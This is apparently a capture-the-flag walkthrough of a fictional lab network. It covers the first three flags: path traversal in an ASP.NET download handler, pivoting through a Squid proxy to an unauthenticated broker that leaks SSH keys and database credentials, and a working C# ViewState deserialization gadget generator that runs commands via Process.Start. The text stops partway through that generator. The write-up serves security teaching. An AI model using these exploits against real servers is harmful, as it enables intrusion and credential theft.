# Cypher Creek — The Scaling of Mt. Ransummit

## Full Walkthrough (Flags 1–8)

This is a complete, reproducible walkthrough of the *Cypher Creek — The Scaling of Mt. Ransummit* network. It starts from a fresh attacker machine on the VPN (`10.10.100.2`) with no credentials and walks through every host, credential, exploit, and flag in the order they are reached.

The target network is `192.168.140.0/24` and the entry point is `192.168.140.10`. During the room the following hosts and identities become relevant:

| Address | Hostname | Role |
|---|---|---|
| `192.168.140.10` | `stream-web` | Public IIS / ASP.NET media portal |
| `192.168.140.11` | `stream-broker` | Internal data-bus message broker (only via proxy) |
| `192.168.140.20` | `creek-gw` | Linux data-bus relay / gateway |
| `192.168.140.25` | `CREEK-FS` | Domain-joined Windows file server |
| `192.168.140.30` | `DC-CREEK` | Child domain controller (`creek.cypher.local`) |
| `192.168.140.31` | `DC-CYPHER` | Parent domain controller (`cypher.local`) |
| `192.168.140.40` | `SUMMIT-DC` | Forest root domain controller (`ransommit.summit`) |
| `192.168.140.41` | `summit-vault` | Keystone KMS / custody service |
| `192.168.140.42` | `summit-sign` | Ledger signing daemon |
| `192.168.140.43` | `summit-sql` | SQL Server / shard database |
| `192.168.140.46` | `summit-wallet` | Vault web application |
| `192.168.140.250` | `ip-192-168-140-250` | Squid proxy, Samba, Node API host |

The eight flags correspond to the eight checkpoints:

1. The Stream's Public Face (`stream-web`)
2. The Midnight Sweep (`stream-broker`)
3. Where the stream leaves the town (`creek-gw`)
4. The Town's Records (`CREEK-FS`)
5. The Town's Keeper (`DC-CREEK`)
6. The Town's Crown (`DC-CYPHER`)
7. Andy I. Tibet's Office (`SUMMIT-DC`)
8. The Vault Door (`summit-wallet`)

Where a very large raw log is quoted, the exact command is shown and only the relevant lines are reproduced; the omission is called out explicitly in the text.

### Table of contents

1. [Flag 1 — The Stream's Public Face (`stream-web`)](#flag-1--the-streams-public-face-stream-web)
2. [Flag 2 — The Midnight Sweep (`stream-broker`)](#flag-2--the-midnight-sweep-stream-broker)
3. [Flag 3 — Where the Stream Leaves the Town (`creek-gw`)](#flag-3--where-the-stream-leaves-the-town-creek-gw)
4. [Flag 4 — The Town's Records (`CREEK-FS`)](#flag-4--the-towns-records-creek-fs)
5. [Flag 5 — The Town's Keeper (`DC-CREEK`)](#flag-5--the-towns-keeper-dc-creek)
6. [Flag 6 — The Town's Crown (`DC-CYPHER`)](#flag-6--the-towns-crown-dc-cypher)
7. [Flag 7 — Andy I. Tibet's Office (`SUMMIT-DC`)](#flag-7--andy-i-tibets-office-summit-dc)
8. [Flag 8 — The Vault Door (`summit-wallet`)](#flag-8--the-vault-door-summit-wallet)

### Tools used

A standard penetration-testing Linux attack machine is assumed, with:

* `nmap`, `curl`, `ffuf`, `hashcat`, `openssl`, `python3`, `mono`/`mcs`
* Impacket (`GetADUsers.py`, `GetUserSPNs.py`, `GetNPUsers.py`, `addcomputer.py`, `rbcd.py`, `getST.py`, `smbclient.py`, `secretsdump.py`, `reg.py`, `psexec.py`, `ticketer.py`, `raiseChild.py`)
* `ldap-utils`/`ldap3` and a C# compiler for the ViewState generator
* For the Windows-side pivot stages: PuTTY `plink.exe`, OpenSSH for Windows, and PowerShell where noted

The commands are written as they were run against the `192.168.140.0/24` network. Filenames such as `svc-databus.key`, `Administrator.ccache`, `sq10-chain.crt`, etc. are local working files created by the commands shown.

---

## Flag 1 — The Stream's Public Face (`stream-web`)

### 1.1 Host discovery

We started with a ping sweep of the `192.168.140.0/24` network:

```bash
nmap -sn -n -T4 --min-rate 1000 -oN pingsweep.txt 192.168.140.0/24
```

Output:

```text
# Nmap 7.993 scan initiated Mon Dec 21 16:23:13 2026 as: nmap -sn -n -T4 --min-rate 1000 -oN pingsweep.txt 192.168.140.0/24
Nmap scan report for 192.168.140.1
Host is up (0.067s latency).
Nmap scan report for 192.168.140.10
Host is up (0.13s latency).
Nmap scan report for 192.168.140.250
Host is up (0.067s latency).
# Nmap done at Mon Dec 21 16:23:16 2026 -- 256 IP addresses (3 hosts up) scanned in 2.47 seconds
```

Only `.1` (gateway), `.10` and `.250` answered directly. A full TCP scan of `.10` showed a single open port:

```bash
nmap -Pn -n -sS -sC -sV -p- -T4 --min-rate 1500 --max-retries 2 --open \
  --host-timeout 900s -oN nmap-192.168.140.10.txt 192.168.140.10
```

```text
# Nmap 7.993 scan initiated Mon Dec 21 16:23:13 2026 as: nmap -Pn -n -sS -sC -sV -p- -T4 --min-rate 1500 --max-retries 2 --open --host-timeout 900s -oN nmap-192.168.140.10.txt 192.168.140.10
Nmap scan report for 192.168.140.10
Host is up (0.080s latency).
Not shown: 65534 filtered tcp ports (no-response)
Some closed ports may be reported as filtered due to --defeat-rst-ratelimit
PORT   STATE SERVICE    VERSION
80/tcp open  tcpwrapped

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Mon Dec 21 16:25:09 2026 -- 1 IP address (1 host up) scanned in 115.80 seconds
```

Because nmap labels port 80 `tcpwrapped`, we confirmed the HTTP stack manually:

```bash
curl -s -i http://192.168.140.10/
```

```http
HTTP/1.1 200 OK
Cache-Control: private
Content-Type: text/html; charset=utf-8
Server: Microsoft-IIS/10.0
X-AspNet-Version: 4.0.30319
X-Powered-By: ASP.NET
Date: Mon, 21 Dec 2026 16:23:27 GMT
Content-Length: 4200
```

The page is an ASP.NET WebForms application titled *Cypher Creek Stream*. The HTML contains the usual ASP.NET hidden fields and a navigation bar:

```html
<form method="post" action="./" id="form1">
<input type="hidden" name="__VIEWSTATE" id="__VIEWSTATE" value="/wEPDwUKLTc3Nzg3OTY1MA9kFgICAw9kFgQCBQ8PFgIeBFRleHQFDDYgY2hhbm5lbChzKWRkAgcPFgIeC18hSXRlbUNvdW50AgYWDGYPZBYCZg8VBBFDcmVlayBWYWxsZXkgTmV3cwROZXdzBGxpdmUETElWRWQCAQ9kFgJmDxUEElN1bW1pdCBXZWF0aGVyIENhbQdXZWF0aGVyBGxpdmUETElWRWQCAg9kFgJmDxUEElRvd24gSGFsbCBTZXNzaW9ucwVDaXZpYwN2b2QDVk9EZAIDD2QWAmYPFQQJQ3lwaGVyIEZNBVJhZGlvBGxpdmUETElWRWQCBA9kFgJmDxUEE1RyYWlsaGVhZCBUaW1lbGFwc2UGTmF0dXJlA3ZvZANWT0RkAgUPZBYCZg8VBBFNYXJrZXQgU3F1YXJlIENhbQRMaXZlBGxpdmUETElWRWRkOi+/S5ZxafbNBDtLJliu/ShKNV0=" />

<input type="hidden" name="__VIEWSTATEGENERATOR" id="__VIEWSTATEGENERATOR" value="CA0B0334" />
<input type="hidden" name="__EVENTVALIDATION" id="__EVENTVALIDATION" value="/wEdAAMKUpZRIAJC6u9K+aJz6AyOJy3pjLgyNr58jsdLjyzCdY7U3Vc0WZ+wxclqyPFfzmPCwUaPGRWfWue/W4aAmKd3osIJ9g==" />
    <div class="wrap">
        <nav><a href="Default.aspx">Channels</a><a href="Streams.aspx">Schedule</a><a href="Download.aspx?file=schedule.ics">Downloads</a></nav>
```

The query-string link to `Download.aspx?file=...` immediately stands out as the first thing to test.

### 1.2 Enumerating the web root

We ran `ffuf` against `.aspx` files using a small wordlist:

```bash
ffuf -u http://192.168.140.10/FUZZ.aspx \
  -w /usr/share/seclists/Discovery/Web-Content/raft-small-words-lowercase.txt \
  -t 40 -rate 100 -ac -mc 200,204,301,302,307,401,403 -timeout 15 \
  -o ffuf-root-aspx.json -of json
```

The three real pages found were:

```text
download                [Status: 200, Size: 119, Words: 10, Lines: 4, Duration: 71ms]
default                 [Status: 200, Size: 4212, Words: 1128, Lines: 86, Duration: 66ms]
streams                 [Status: 200, Size: 2097, Words: 152, Lines: 41, Duration: 67ms]
```

A second pass with extensions found `/assets`:

```bash
ffuf -u http://192.168.140.10/FUZZ \
  -w /home/quest/ARTEX/wordlists/common.txt \
  -e .aspx,.ashx,.asmx,.svc,.txt,.csv,.json,.xml,.config,.zip,.bak \
  -t 40 -rate 100 -ac -mc 200,204,301,302,307,401,403 -timeout 15 \
  -o ffuf-targeted.json -of json -v
```

Relevant result:

```text
assets                  [Status: 301, Size: 152, Words: 9, Lines: 2, Duration: 80ms]
| URL | http://192.168.140.10/assets
| --> | http://192.168.140.10/assets/
    * FUZZ: assets
```

Directory listing of `/assets/` was disabled (`403.14`), so we left it alone for now. The `/trace.axd` endpoint existed but was configured with the default `localOnly` restriction:

```bash
curl -s http://192.168.140.10/trace.axd
```

The response was the ASP.NET “Trace Error” page explaining:

```text
Description: The current trace settings prevent trace.axd from being viewed remotely (for security reasons).
```

No other pages, headers, vhosts, or files were found by fuzzing.

### 1.3 Path traversal in `Download.aspx`

The download page with no parameter gave:

```bash
curl -s 'http://192.168.140.10/Download.aspx'
```

```text
Cypher Creek Stream - asset download
usage: Download.aspx?file=<asset>
assets: schedule.ics, channels.csv, logo.txt
```

The source of `Download.aspx` is in the web root and the same `file` parameter is vulnerable to directory traversal. Requesting `../Default.aspx` returned the raw server-side source instead of an asset:

```bash
curl -s 'http://192.168.140.10/Download.aspx?file=../Default.aspx'
```

```aspx
<%@ Page Language="C#" AutoEventWireup="true" EnableViewState="true" %>
<%@ Import Namespace="System.Collections.Generic" %>
<script runat="server">
    // Static catalog of township channels (no DB on the web tier).
    static readonly string[,] Channels = {
        {"Creek Valley News",   "News",    "LIVE"},
        {"Summit Weather Cam",  "Weather", "LIVE"},
        {"Town Hall Sessions",  "Civic",   "VOD"},
        {"Cypher FM",           "Radio",   "LIVE"},
        {"Trailhead Timelapse", "Nature",  "VOD"},
        {"Market Square Cam",   "Live",    "LIVE"}
    };

    protected void Page_Load(object sender, EventArgs e)
    {
        if (!IsPostBack) BindChannels("");
    }

    protected void btnSearch_Click(object sender, EventArgs e)
    {
        BindChannels((txtSearch.Text ?? "").Trim());
    }

    void BindChannels(string q)
    {
        var rows = new List<string[]>();
        for (int i = 0; i < Channels.GetLength(0); i++)
        {
            string name = Channels[i,0], cat = Channels[i,1], st = Channels[i,2];
            if (q.Length == 0 || name.ToLower().Contains(q.ToLower()) || cat.ToLower().Contains(q.ToLower()))
                rows.Add(new[]{ name, cat, st });
        }
        rptChannels.DataSource = rows;
        rptChannels.DataBind();
        lblCount.Text = rows.Count + " channel(s)";
    }
</script>
```

The source of the handler itself confirmed the bug:

```bash
curl -s 'http://192.168.140.10/Download.aspx?file=../Download.aspx'
```

```aspx
<%@ Page Language="C#" AutoEventWireup="true" EnableViewState="false" %>
<%@ Import Namespace="System.IO" %>
<script runat="server">
    // Cypher Creek Stream - media/asset download handler.
    // Serves channel assets (schedule, logos, exports) from the media folder.
    protected void Page_Load(object sender, EventArgs e)
    {
        string f = Request.QueryString["file"];
        if (string.IsNullOrEmpty(f))
        {
            Response.ContentType = "text/plain";
            Response.Write("Cypher Creek Stream - asset download\r\n");
            Response.Write("usage: Download.aspx?file=<asset>\r\n");
            Response.Write("assets: schedule.ics, channels.csv, logo.txt\r\n");
            return;
        }
        string baseDir = Server.MapPath("~/assets/");
        string full = Path.Combine(baseDir, f);            // NOTE: no canonicalisation / allow-list
        if (!File.Exists(full))
        {
            Response.StatusCode = 404;
            Response.ContentType = "text/plain";
            Response.Write("asset not found: " + f);
            return;
        }
        Response.ContentType = "application/octet-stream";
        Response.AddHeader("Content-Disposition", "attachment; filename=\"" + Path.GetFileName(full) + "\"");
        Response.WriteFile(full);
    }
</script>
```

Because `Server.MapPath("~/assets/")` resolves to `C:\inetpub\CypherCreekStream\assets\` and `Path.Combine` does not normalize `..`, `../web.config` reads the application configuration file:

```bash
curl -s 'http://192.168.140.10/Download.aspx?file=../web.config'
```

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!--
  Cypher Creek Stream  (stream-web)
  Community media portal for the Cypher Creek township feeds.
  Front-end web tier only - publishes viewer telemetry to the internal
  data-bus broker. No customer DB on this tier (catalog is static).
-->
<configuration>
  <appSettings>
    <add key="Site.Name" value="Cypher Creek Stream" />
    <add key="Site.Environment" value="production" />
    <add key="Site.Tagline" value="Every channel in the valley, one portal." />
    <!-- Internal telemetry / event data-bus (DMZ-internal broker, not public).
         The web tier POSTs viewer events here; ops consume them downstream. -->
    <add key="DataBus.Endpoint" value="http://192.168.140.11:8808" />
    <add key="DataBus.PublishQueue" value="web.telemetry" />
    <add key="DataBus.EventQueue" value="web.events" />
    <add key="DataBus.ServiceToken" value="cd896931d8f118a598c8b8ba9581c1a157c86362" />
  </appSettings>
  <system.web>
    <pages enableViewStateMac="true" viewStateEncryptionMode="Never" />
    <compilation debug="false" targetFramework="4.5" />
    <httpRuntime targetFramework="4.5" enableVersionHeader="true" />
    <!-- machineKey pinned so the farm nodes share ViewState/forms state.
         (Single node today; kept static from the old 3-node farm image.) -->
    <machineKey
      compatibilityMode="Framework20SP1"
      validationKey="0263E32F535A3D36154759DE820AA72B6634858EA0C9C23EDBD74DAE0006C8C5E2EE4DB85C2B9C0A2C66FAE9727C8E7FD003CCF929A90ECC7719FD47EFA862E6"
      decryptionKey="A09290D68DEB0E0AA03C2B67D9FEAB240D5BCD67F66BC915"
      validation="SHA1"
      decryption="AES" />
    <customErrors mode="Off" />
  </system.web>
  <system.webServer>
    <defaultDocument>
      <files>
        <clear />
        <add value="Default.aspx" />
      </files>
    </defaultDocument>
    <httpErrors errorMode="Detailed" />
  </system.webServer>
</configuration>
```

The configuration gives us three important pieces of information for later:

* The internal data-bus endpoint is `http://192.168.140.11:8808`, which is not reachable directly.
* The ASP.NET `machineKey` is static, and ViewState encryption is disabled (`viewStateEncryptionMode="Never"`), which will let us forge a ViewState payload later.
* `customErrors` is off and detailed errors are enabled.

The application also has an `App_Data` folder. The flag is a file inside it:

```bash
curl -s -i 'http://192.168.140.10/Download.aspx?file=../App_Data/flag.txt'
```

```http
HTTP/1.1 200 OK
Cache-Control: private
Content-Type: application/octet-stream
Server: Microsoft-IIS/10.0
Content-Disposition: attachment; filename="flag.txt"
X-AspNet-Version: 4.0.30319
X-Powered-By: ASP.NET
Date: Tue, 22 Dec 2026 05:35:17 GMT
Content-Length: 39

THM{th3_str34ms_publ1c_f4c3_7cb4a743}
```

We also verified arbitrary file read outside the web root (`../../../Windows/win.ini`), which confirmed the handler is a full arbitrary-file-read primitive, not just a web-root traversal.

**Flag 1:** `THM{th3_str34ms_publ1c_f4c3_7cb4a743}` — found in `C:\inetpub\CypherCreekStream\App_Data\flag.txt`, retrieved with `Download.aspx?file=../App_Data/flag.txt`.
---

## Flag 2 — The Midnight Sweep (`stream-broker`)

### 2.1 Mapping `192.168.140.250` and finding the forward proxy

The second directly reachable host from the ping sweep was `192.168.140.250`. A full TCP scan showed six open ports:

```bash
nmap -Pn -n -sS -p- -T4 --min-rate 1200 --max-retries 2 --open \
  -oN nmap-full-192.168.140.250.txt 192.168.140.250
```

```text
# Nmap 7.993 scan initiated Mon Dec 21 16:28:27 2026 as: nmap -Pn -n -sS -p- -T4 --min-rate 1200 --max-retries 2 --open -oN nmap-full-192.168.140.250.txt 192.168.140.250
Nmap scan report for 192.168.140.250
Host is up (0.41s latency).
Not shown: 65529 closed tcp ports (reset)
PORT     STATE SERVICE
22/tcp   open  ssh
139/tcp  open  netbios-ssn
443/tcp  open  https
445/tcp  open  microsoft-ds
1337/tcp open  waste
8080/tcp open  http-proxy

# Nmap done at Mon Dec 21 16:29:09 2026 -- 1 IP address (1 host up) scanned in 42.55 seconds
```

Service/version and SMB checks identified the host as Ubuntu with Samba, Node/Express on 1337, and a Squid proxy on 8080:

```bash
nmap -Pn -n -sV -sC -p 1337,443 -oN nmap-1337-443-250.txt 192.168.140.250
```

```text
PORT     STATE SERVICE VERSION
443/tcp  open  https?
1337/tcp open  http    Node.js Express framework
|_http-title: Error
```

```bash
nmap -Pn -n -p 139,445 \
  --script smb-os-discovery,smb-enum-shares,smb2-security-mode,smb-security-mode \
  -oN nmap-smb-250.txt 192.168.140.250
```

```text
Host script results:
| smb-security-mode:
|   account_used: guest
|   authentication_level: user
|   challenge_response: supported
|_  message_signing: disabled (dangerous, but default)
| smb-os-discovery:
|   OS: Windows 6.1 (Samba 4.7.6-Ubuntu)
|   Computer name: ip-192-168-140-250
|   NetBIOS computer name: IP-192-168-140-250\x00
|   Domain name: ap-south-1.compute.internal
|   FQDN: ip-192-168-140-250.ap-south-1.compute.internal
|   System time: 2026-12-21T16:26:13+00:00
| smb2-security-mode:
|   3.1.1:
|_    Message signing enabled but not required
| smb-enum-shares:
|   account_used: guest
|   \\192.168.140.250\IPC$:
|     Type: STYPE_IPC_HIDDEN
|     Comment: IPC Service (ip-192-168-140-250 server (Samba, Ubuntu))
|     Users: 1
|     Max Users: <unlimited>
|     Path: C:\tmp
|     Anonymous access: READ/WRITE
|     Current user access: READ/WRITE
|   \\192.168.140.250\print$:
|     Type: STYPE_DISKTREE
|     Comment: Printer Drivers
|     Users: 0
|     Max Users: <unlimited>
|     Path: C:\var\lib\samba\printers
|     Anonymous access: <none>
|_    Current user access: <none>
```

The interesting port was 8080. A plain HTTP request through it confirmed Squid `3.5.27`:

```bash
curl -s -i -x http://192.168.140.250:8080 http://192.168.140.10/
```

```http
HTTP/1.1 200 OK
Cache-Control: private
Content-Type: text/html; charset=utf-8
Server: Microsoft-IIS/10.0
X-AspNet-Version: 4.0.30319
X-Powered-By: ASP.NET
Date: Mon, 21 Dec 2026 16:28:53 GMT
Content-Length: 4200
X-Cache: MISS from ip-192-168-140-250
X-Cache-Lookup: MISS from ip-192-168-140-250:8080
Via: 1.1 ip-192-168-140-250 (squid/3.5.27)
Connection: keep-alive
```

CONNECT requests are blocked by this Squid (`403`), but ordinary HTTP forwarding works. That is enough to reach internal HTTP services.

### 2.2 Reaching the broker from `web.config`

The leaked `web.config` from Flag 1 gave the internal broker address:

```xml
<add key="DataBus.Endpoint" value="http://192.168.140.11:8808" />
<add key="DataBus.PublishQueue" value="web.telemetry" />
<add key="DataBus.EventQueue" value="web.events" />
<add key="DataBus.ServiceToken" value="cd896931d8f118a598c8b8ba9581c1a157c86362" />
```

Direct access to `.11:8808` is filtered:

```bash
nmap -Pn -n -p 80,443,8808 -T4 --host-timeout 30s -oN nmap-8808-192.168.140.11.txt 192.168.140.11
```

```text
Nmap scan report for 192.168.140.11
Host is up.

PORT     STATE    SERVICE
80/tcp   filtered http
443/tcp  filtered https
8808/tcp filtered ssports-bcast
```

Through the Squid proxy, however, the broker is reachable. Its banner identifies it as `CypherDataBus/1.2`:

```bash
curl -s -x http://192.168.140.250:8080 http://192.168.140.11:8808/
```

```json
{
  "service": "CypherDataBus",
  "version": "1.2",
  "endpoints": [
    "/health",
    "/api/queues",
    "/api/peek?queue=<name>",
    "/api/sub?queue=<name>",
    "/api/pub?queue=<name>"
  ]
}
```

No token is required for the API even though `web.config` mentions a `ServiceToken`.

### 2.3 Enumerating the broker API

We first fuzzed the API surface through Squid:

```bash
ffuf -u http://192.168.140.11:8808/api/FUZZ \
  -w /tmp/sq10/apiwords_all.txt \
  -x http://192.168.140.250:8080 \
  -H 'Cache-Control: no-cache' \
  -mc 200,201,204,301,302,400,401,403,405,500 \
  -t 20 -timeout 8 -s -o ffuf-broker-api.json -of json
```

Only `queues` returned a new response; the useful endpoints were already listed by the root banner. A broader wordlist against the root confirmed there were no hidden files or routes.

The health endpoint gives an overview of every queue:

```bash
curl -s -x http://192.168.140.250:8080 http://192.168.140.11:8808/health
```

```json
{
  "status": "ok",
  "node_id": "stream-broker",
  "time": "2026-12-22T05:44:27Z",
  "uptime_s": 18278,
  "queues": {
    "web.telemetry": 2,
    "web.events": 1,
    "gw.provision": 1,
    "gw.deploy": 1,
    "gw.provision.bak": 1,
    "db.replication": 1,
    "backup.jobs": 1,
    "admin.notify": 1,
    "broker.identity": 1
  },
  "published": 0,
  "consumed": 0
}
```

`/api/queues` lists each queue and whether it is retained:

```bash
curl -s -x http://192.168.140.250:8080 http://192.168.140.11:8808/api/queues
```

```json
{
  "queues": [
    {
      "queue": "web.telemetry",
      "depth": 2,
      "retained": false
    },
    {
      "queue": "web.events",
      "depth": 1,
      "retained": false
    },
    {
      "queue": "gw.provision",
      "depth": 1,
      "retained": true
    },
    {
      "queue": "gw.deploy",
      "depth": 1,
      "retained": true
    },
    {
      "queue": "gw.provision.bak",
      "depth": 1,
      "retained": true
    },
    {
      "queue": "db.replication",
      "depth": 1,
      "retained": true
    },
    {
      "queue": "backup.jobs",
      "depth": 1,
      "retained": true
    },
    {
      "queue": "admin.notify",
      "depth": 1,
      "retained": false
    },
    {
      "queue": "broker.identity",
      "depth": 1,
      "retained": true
    }
  ]
}
```

### 2.4 Reading the retained messages

Each retained queue can be read with `/api/peek?queue=<name>`. These queues contain the operational handoff material for the rest of the network.

`gw.provision` holds the SSH private key for `svc-databus@192.168.140.20`:

```bash
curl -s -x http://192.168.140.250:8080 \
  'http://192.168.140.11:8808/api/peek?queue=gw.provision'
```

```json
{
  "queue": "gw.provision",
  "messages": [
    {
      "retained": true,
      "ts": "2026-10-19T23:02:11Z",
      "payload": {
        "type": "provisioning-handoff",
        "note": "Data-bus relay config. This broker drains gateway-bound queues and ships spool payloads to creek-gw over SSH. The relay authenticates to creek-gw as the svc-databus service account using the deploy key below (scp -> /opt/databus/spool). Key is retained here so the relay can be re-provisioned without a human.",
        "relay_target": {
          "host": "creek-gw",
          "ip": "192.168.140.20",
          "ssh_port": 22,
          "ssh_user": "svc-databus",
          "spool_path": "/opt/databus/spool"
        },
        "ssh_private_key": "-----BEGIN OPENSSH PRIVATE KEY-----\nb3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAAAMwAAAAtzc2gtZW\nQyNTUxOQAAACC33algPF88s3ZnkcJwAKMPwjQzr4ZCNyOAfpKolW2rCgAAAMCTrtluk67Z\nbgAAAAtzc2gtZWQyNTUxOQAAACC33algPF88s3ZnkcJwAKMPwjQzr4ZCNyOAfpKolW2rCg\nAAAEC7Sdbcx0bEwCVWbwIqjqYhJtUQaKwJL+STbKuQHOOsZbfdqWA8XzyzdmeRwnAAow/C\nNDOvhkI3I4B+kqiVbasKAAAAOXN2Yy1kYXRhYnVzQHN0cmVhbS1icm9rZXIgKGRhdGEtYn\nVzIHB1c2gga2V5IC0+IGNyZWVrLWd3KQECAwQ=\n-----END OPENSSH PRIVATE KEY-----\n"
      }
    }
  ]
}
```

We saved the key exactly as it appeared:

```bash
curl -s -x http://192.168.140.250:8080 \
  'http://192.168.140.11:8808/api/peek?queue=gw.provision' \
  | jq -r '.messages[0].payload.ssh_private_key' > svc-databus.key
chmod 600 svc-databus.key
```

`gw.deploy` contains a lower-privileged `svc-deploy` key:

```bash
curl -s -x http://192.168.140.250:8080 \
  'http://192.168.140.11:8808/api/peek?queue=gw.deploy'
```

```json
{
  "queue": "gw.deploy",
  "messages": [
    {
      "retained": true,
      "ts": "2026-10-18T22:14:00Z",
      "payload": {
        "type": "deploy-key",
        "note": "CI deploy relay key for svc-deploy (scp build artifacts -> creek-gw:/srv/deploy). Lower-priv than the provisioning relay.",
        "relay_target": {
          "host": "creek-gw",
          "ip": "192.168.140.20",
          "ssh_user": "svc-deploy",
          "ssh_port": 22
        },
        "ssh_private_key": "-----BEGIN OPENSSH PRIVATE KEY-----\nb3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAAAMwAAAAtzc2gtZW\nQyNTUxOQAAACA0w+8wcnSbRsEKoTwKj7BN1yivhJfO3saKxmtc7S40HQAAAKj4PsWT+D7F\nkwAAAAtzc2gtZWQyNTUxOQAAACA0w+8wcnSbRsEKoTwKj7BN1yivhJfO3saKxmtc7S40HQ\nAAAEBVOCPrUW70OBxo8xMc/aueEB2cGl/MgZCHJWdiV6TIzTTD7zBydJtGwQqhPAqPsE3X\nKK+El87exorGa1ztLjQdAAAAJXN2Yy1kZXBsb3lAY3JlZWstZ3cgKENJIGRlcGxveSByZW\nxheSk=\n-----END OPENSSH PRIVATE KEY-----\n"
      }
    }
  ]
}
```

`gw.provision.bak` is an archived `svc-databus` key:

```bash
curl -s -x http://192.168.140.250:8080 \
  'http://192.168.140.11:8808/api/peek?queue=gw.provision.bak'
```

```json
{
  "queue": "gw.provision.bak",
  "messages": [
    {
      "retained": true,
      "ts": "2026-10-18T22:14:00Z",
      "payload": {
        "type": "provisioning-handoff (ARCHIVED)",
        "note": "PREVIOUS svc-databus push key. Rotated out 2026-09-30, retained for rollback only -- current relay uses the key on gw.provision.",
        "relay_target": {
          "host": "creek-gw",
          "ip": "192.168.140.20",
          "ssh_user": "svc-databus",
          "ssh_port": 22
        },
        "ssh_private_key": "-----BEGIN OPENSSH PRIVATE KEY-----\nb3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAAAMwAAAAtzc2gtZW\nQyNTUxOQAAACBSd50XVly5e1e3bHKUtXUMdDCa1NLhw/ssyhD3bHg4WgAAALgBJ5drASeX\nawAAAAtzc2gtZWQyNTUxOQAAACBSd50XVly5e1e3bHKUtXUMdDCa1NLhw/ssyhD3bHg4Wg\nAAAEAqdDHWoI+MQOXEsc0/hMz97uIYfjCaWcDcAYfv3amVH1J3nRdWXLl7V7dscpS1dQx0\nMJrU0uHD+yzKEPdseDhaAAAALnN2Yy1kYXRhYnVzQHN0cmVhbS1icm9rZXIgKFJPVEFURU\nQgMjAyNi0wOS0zMCkBAgMEBQYH\n-----END OPENSSH PRIVATE KEY-----\n"
      }
    }
  ]
}
```

`backup.jobs` and `db.replication` provide additional credentials for the internal network:

```bash
curl -s -x http://192.168.140.250:8080 \
  'http://192.168.140.11:8808/api/peek?queue=backup.jobs'
```

```json
{
  "queue": "backup.jobs",
  "messages": [
    {
      "retained": true,
      "ts": "2026-10-18T22:14:00Z",
      "payload": {
        "type": "backup-job",
        "note": "nightly spool backup to internal object store",
        "s3": {
          "endpoint": "http://creek-backup.creek.cypher.local:9000",
          "bucket": "databus-spool",
          "access_key": "CREEKBKP7F3A2D",
          "secret_key": "c7a1f0e9b84d2c6f5a3e1d0b9c8a7f6e"
        }
      }
    }
  ]
}
```

```bash
curl -s -x http://192.168.140.250:8080 \
  'http://192.168.140.11:8808/api/peek?queue=db.replication'
```

```json
{
  "queue": "db.replication",
  "messages": [
    {
      "retained": true,
      "ts": "2026-10-18T22:14:00Z",
      "payload": {
        "type": "replication-config",
        "note": "creek telemetry DB replica feed",
        "dsn": "postgresql://replicator:R3pl1c4te-Cr33k!2026@creek-sql.creek.cypher.local:5432/telemetry"
      }
    }
  ]
}
```

### 2.5 The broker restart and the flag

The broker process was later restarted during the session; its `uptime_s` reset and a new retained queue named `broker.identity` appeared. Peeking at it reveals the flag:

```bash
curl -s -x http://192.168.140.250:8080 \
  'http://192.168.140.11:8808/api/peek?queue=broker.identity'
```

```json
{
  "queue": "broker.identity",
  "messages": [
    {
      "retained": true,
      "ts": "2026-10-18T22:14:00Z",
      "payload": {
        "type": "node-identity",
        "note": "stream-broker self-attestation marker. Published at service start from /root/flag.txt so relay fleets can verify the originating node in spool batch headers.",
        "node": "stream-broker",
        "marker": "THM{m1dn1ght_d4ta_bus_br0ker_e5f80679}"
      }
    }
  ]
}
```

We also ran a sweep of the rest of the broker surface: queue names accept arbitrary strings including slashes and traversal patterns, `/api/sub` and `/api/pub` work without auth, and no query parameter changed the output. Attempts to publish marker messages to the relay queues never reached `creek-gw`, so the retained messages plus the broker restart were the only way to obtain the flag from the API.

**Flag 2:** `THM{m1dn1ght_d4ta_bus_br0ker_e5f80679}` — found in the retained `broker.identity` message on `http://192.168.140.11:8808`, originally published from `/root/flag.txt` at service start.
---

## Flag 3 — Where the Stream Leaves the Town (`creek-gw`)

### 3.1 From file read to code execution: forging ASP.NET ViewState

We now had:

* The static `<machineKey>` from `web.config`:
  * `validationKey = 0263E32F535A3D36154759DE820AA72B6634858EA0C9C23EDBD74DAE0006C8C5E2EE4DB85C2B9C0A2C66FAE9727C8E7FD003CCF929A90ECC7719FD47EFA862E6`
  * `validation = SHA1`
  * `compatibilityMode = Framework20SP1`
  * `viewStateEncryptionMode = Never`
* The ViewState generator value on `Default.aspx`: `__VIEWSTATEGENERATOR=CA0B0334`.
* The source of `Default.aspx`, which shows the page uses a `SortedSet<string>` / `Repeater` and does not set a `ViewStateUserKey`.

This is the classic ASP.NET ViewState deserialization scenario: when MAC validation is enabled but the `machineKey` is known, a forged ViewState can be signed with the leaked validation key and deserialized by the server. We generated a `TypeConfuseDelegate` gadget chain (a `SortedSet<string>` with a delegate invocation list that calls `Process.Start`) and wrapped it in an unsigned `LosFormatter` payload, then computed the `HMACSHA1` MAC over the payload plus the little-endian generator value.

The C# payload generator we built for Mono:

```csharp
using System;
using System.Collections.Generic;
using System.Reflection;
using System.Web.UI;
using System.IO;
using System.Diagnostics;
class T {
 static void Main(string[] args) {
   string cmd = args[0];
   string full = "cmd /c " + cmd;
   string[] parts = full.Split(new char[]{' '}, 2);
   string fileName = parts[0];
   string arguments = parts.Length>1 ? parts[1] : "";
   Comparison<string> da = new Comparison<string>(String.Compare);
   Comparison<string> d = (Comparison<string>)MulticastDelegate.Combine(da, da);
   IComparer<string> comp = Comparer<string>.Create(d);
   SortedSet<string> set = new SortedSet<string>(comp);
   set.Add(fileName);
   set.Add(arguments);
   FieldInfo fi = typeof(MulticastDelegate).GetField("delegates", BindingFlags.NonPublic|BindingFlags.Instance);
   if (fi == null) fi = typeof(MulticastDelegate).GetField("_invocationList", BindingFlags.NonPublic|BindingFlags.Instance);
   Delegate[] invoke_list = new Delegate[] { new Func<string,string,Process>(Process.Start), da };
   fi.SetValue(d, invoke_list);
   LosFormatter lf = new LosFormatter();
   StringWriter sw = new StringWriter();
   lf.Serialize(sw, set);
   string b64 = sw.ToString();
   File.WriteAllText(args[1], b64);
